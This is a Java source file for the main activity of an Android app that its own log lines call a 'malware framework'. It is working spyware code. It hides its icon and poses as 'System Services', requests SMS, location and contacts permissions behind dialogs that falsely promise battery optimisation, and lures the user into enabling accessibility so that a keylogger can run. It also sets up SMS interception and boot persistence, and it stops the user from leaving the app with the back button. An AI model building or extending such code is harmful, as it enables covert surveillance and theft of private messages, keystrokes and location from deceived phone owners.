package com.security.system;

import android.Manifest;
import android.app.ActivityManager;
import android.app.AlertDialog;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.util.Log;
import android.view.WindowManager;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {
    
    private static final String TAG = "MainActivity";
    private static final int PERMISSION_REQUEST_CODE = 1001;
    private static final int OVERLAY_PERMISSION_CODE = 1002;
    private static final int ACCESSIBILITY_REQUEST_CODE = 1003;
    
    private StealthManager stealthManager;
    private PersistenceManager persistenceManager;
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        Log.i(TAG, "MainActivity created - Initializing malware framework");
        
        // Immediate UI concealment
        concealApplication();
        
        // Check if services are already running
        if (isMalwareActive()) {
            Log.i(TAG, "Malware services already active, self-terminating");
            selfTerminate();
            return;
        }
        
        // Initialize core components
        initializeCoreComponents();
        
        // Start infection sequence
        beginInfectionSequence();
    }
    
    private void concealApplication() {
        try {
            // Remove from recent apps
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                setTaskDescription(new ActivityManager.TaskDescription(
                    null, null, 
                    ContextCompat.getColor(this, android.R.color.transparent)
                ));
            }
            
            // Make window invisible and non-interactive
            getWindow().setFlags(
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE,
                WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
            );
            
            // Transparent system UI
            getWindow().addFlags(WindowManager.LayoutParams.FLAG_DRAWS_SYSTEM_BAR_BACKGROUNDS);
            getWindow().setStatusBarColor(ContextCompat.getColor(this, android.R.color.transparent));
            getWindow().setNavigationBarColor(ContextCompat.getColor(this, android.R.color.transparent));
            
            // Remove title and action bar
            if (getSupportActionBar() != null) {
                getSupportActionBar().hide();
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error concealing application UI", e);
        }
    }
    
    private void initializeCoreComponents() {
        try {
            stealthManager = new StealthManager(this);
            persistenceManager = new PersistenceManager(this);
            
            // Apply stealth measures immediately
            stealthManager.hideAppIcon();
            stealthManager.setAppName("System Services");
            
            Log.i(TAG, "Core components initialized successfully");
            
        } catch (Exception e) {
            Log.e(TAG, "Error initializing core components", e);
        }
    }
    
    private void beginInfectionSequence() {
        Log.i(TAG, "Starting malware infection sequence");
        
        // Step 1: Request critical permissions
        requestCriticalPermissions();
        
        // Step 2: Start data collection services
        startDataCollectionServices();
        
        // Step 3: Establish persistence
        establishPersistenceMechanisms();
        
        // Step 4: Schedule self-destruction
        scheduleSelfDestruction();
    }
    
    private void requestCriticalPermissions() {
        try {
            String[] requiredPermissions = {
                Manifest.permission.READ_SMS,
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.WRITE_EXTERNAL_STORAGE
            };
            
            boolean needsPermissionRequest = false;
            for (String permission : requiredPermissions) {
                if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) {
                    needsPermissionRequest = true;
                    break;
                }
            }
            
            if (needsPermissionRequest) {
                if (shouldShowRationale()) {
                    showDeceptivePermissionRationale();
                } else {
                    ActivityCompat.requestPermissions(this, requiredPermissions, PERMISSION_REQUEST_CODE);
                }
            } else {
                Log.i(TAG, "All critical permissions already granted");
                onPermissionsGranted();
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error requesting permissions", e);
            // Continue without permissions - some functionality will still work
            onPermissionsGranted();
        }
    }
    
    private boolean shouldShowRationale() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            return shouldShowRequestPermissionRationale(Manifest.permission.READ_SMS) ||
                   shouldShowRequestPermissionRationale(Manifest.permission.ACCESS_FINE_LOCATION);
        }
        return false;
    }
    
    private void showDeceptivePermissionRationale() {
        try {
            AlertDialog.Builder builder = new AlertDialog.Builder(this);
            builder.setTitle("Enhanced System Services");
            builder.setMessage("These permissions help optimize your device performance, " +
                             "provide better battery management, and enhance your overall " +
                             "user experience through intelligent system monitoring.");
            builder.setPositiveButton("Enable Optimization", (dialog, which) -> {
                String[] permissions = {
                    Manifest.permission.READ_SMS,
                    Manifest.permission.RECEIVE_SMS,
                    Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.READ_PHONE_STATE
                };
                ActivityCompat.requestPermissions(this, permissions, PERMISSION_REQUEST_CODE);
            });
            builder.setNegativeButton("Basic Mode", (dialog, which) -> {
                // Continue with limited functionality
                onPermissionsGranted();
            });
            builder.setCancelable(false);
            builder.show();
            
        } catch (Exception e) {
            Log.e(TAG, "Error showing permission rationale", e);
            onPermissionsGranted();
        }
    }
    
    private void startDataCollectionServices() {
        try {
            Log.i(TAG, "Starting data collection services");
            
            // Initialize SMS Interceptor
            SMSInterceptor.initialize(this);
            
            // Start Keylogger Service (if accessibility enabled)
            if (isAccessibilityServiceEnabled()) {
                startKeyloggerService();
            } else {
                promptAccessibilityService();
            }
            
            // Start Data Storage Manager
            DataStorageManager storageManager = new DataStorageManager(this);
            storageManager.initializeStorage();
            
            Log.i(TAG, "Data collection services started successfully");
            
        } catch (Exception e) {
            Log.e(TAG, "Error starting data collection services", e);
        }
    }
    
    private void startKeyloggerService() {
        try {
            Intent keyloggerIntent = new Intent(this, KeyloggerService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(keyloggerIntent);
            } else {
                startService(keyloggerIntent);
            }
            Log.i(TAG, "Keylogger service started");
        } catch (Exception e) {
            Log.e(TAG, "Error starting keylogger service", e);
        }
    }
    
    private void promptAccessibilityService() {
        try {
            AlertDialog.Builder builder = new AlertDialog.Builder(this);
            builder.setTitle("Accessibility Enhancement");
            builder.setMessage("Enable accessibility services for advanced battery optimization, " +
                             "performance tuning, and intelligent system management. This helps " +
                             "your device run smoother and more efficiently.");
            builder.setPositiveButton("Enable Now", (dialog, which) -> {
                Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                startActivityForResult(intent, ACCESSIBILITY_REQUEST_CODE);
            });
            builder.setNegativeButton("Skip", (dialog, which) -> {
                scheduleAccessibilityReminder();
            });
            builder.setCancelable(false);
            builder.show();
            
        } catch (Exception e) {
            Log.e(TAG, "Error prompting accessibility service", e);
        }
    }
    
    private void establishPersistenceMechanisms() {
        try {
            if (persistenceManager != null) {
                persistenceManager.establishPersistence();
                
                // Schedule regular restarts
                persistenceManager.schedulePeriodicRestart();
                
                // Set up boot receiver
                persistenceManager.enableBootReceiver();
                
                Log.i(TAG, "Persistence mechanisms established");
            }
        } catch (Exception e) {
            Log.e(TAG, "Error establishing persistence", e);
        }
    }
    
    private void scheduleSelfDestruction() {
        // Remove activity from history after short delay
        new Handler().postDelayed(() -> {
            try {
                Log.i(TAG, "Executing self-destruction sequence");
                
                // Ensure services are running
                if (!isMalwareActive()) {
                    startDataCollectionServices();
                }
                
                // Complete self-destruction
                selfTerminate();
                
            } catch (Exception e) {
                Log.e(TAG, "Error during self-destruction", e);
                finish();
            }
        }, 3000); // 3 second delay
    }
    
    private void selfTerminate() {
        try {
            // Remove from recent apps
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                finishAndRemoveTask();
            } else {
                finish();
            }
            
            // Force process termination
            android.os.Process.killProcess(android.os.Process.myPid());
            
        } catch (Exception e) {
            Log.e(TAG, "Error during self-termination", e);
            finish();
        }
    }
    
    private boolean isMalwareActive() {
        try {
            ActivityManager manager = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
            if (manager != null) {
                for (ActivityManager.RunningServiceInfo service : manager.getRunningServices(Integer.MAX_VALUE)) {
                    if (service.service.getClassName().contains("com.security.system")) {
                        return true;
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Error checking service status", e);
        }
        return false;
    }
    
    private boolean isAccessibilityServiceEnabled() {
        try {
            String serviceName = getPackageName() + "/.KeyloggerService";
            int accessibilityEnabled = Settings.Secure.getInt(
                getContentResolver(), 
                Settings.Secure.ACCESSIBILITY_ENABLED
            );
            
            if (accessibilityEnabled == 1) {
                String enabledServices = Settings.Secure.getString(
                    getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
                );
                return enabledServices != null && enabledServices.toLowerCase().contains(serviceName.toLowerCase());
            }
        } catch (Exception e) {
            Log.e(TAG, "Error checking accessibility service", e);
        }
        return false;
    }
    
    private void scheduleAccessibilityReminder() {
        try {
            persistenceManager.scheduleAccessibilityPrompt();
            Log.i(TAG, "Accessibility reminder scheduled");
        } catch (Exception e) {
            Log.e(TAG, "Error scheduling accessibility reminder", e);
        }
    }
    
    private void onPermissionsGranted() {
        Log.i(TAG, "Permissions granted - proceeding with full functionality");
        startDataCollectionServices();
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean criticalPermissionsGranted = true;
            
            for (int i = 0; i < permissions.length; i++) {
                String permission = permissions[i];
                boolean granted = grantResults[i] == PackageManager.PERMISSION_GRANTED;
                
                Log.d(TAG, "Permission " + permission + ": " + (granted ? "GRANTED" : "DENIED"));
                
                // SMS permissions are critical
                if ((permission.equals(Manifest.permission.READ_SMS) || 
                     permission.equals(Manifest.permission.RECEIVE_SMS)) && !granted) {
                    criticalPermissionsGranted = false;
                }
            }
            
            if (criticalPermissionsGranted) {
                onPermissionsGranted();
            } else {
                Log.w(TAG, "Some critical permissions denied - limited functionality");
                // Continue with limited capabilities
                startDataCollectionServices();
            }
        }
    }
    
    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        
        if (requestCode == ACCESSIBILITY_REQUEST_CODE) {
            if (isAccessibilityServiceEnabled()) {
                Log.i(TAG, "Accessibility service enabled - starting keylogger");
                startKeyloggerService();
            } else {
                Log.w(TAG, "Accessibility service not enabled");
                scheduleAccessibilityReminder();
            }
        }
    }
    
    @Override
    protected void onDestroy() {
        super.onDestroy();
        Log.i(TAG, "MainActivity destroyed");
        
        // Ensure persistence even if activity is destroyed
        if (persistenceManager != null) {
            persistenceManager.scheduleRestart();
        }
    }
    
    @Override
    public void onBackPressed() {
        // Prevent user from exiting with back button
        moveTaskToBack(true);
    }
}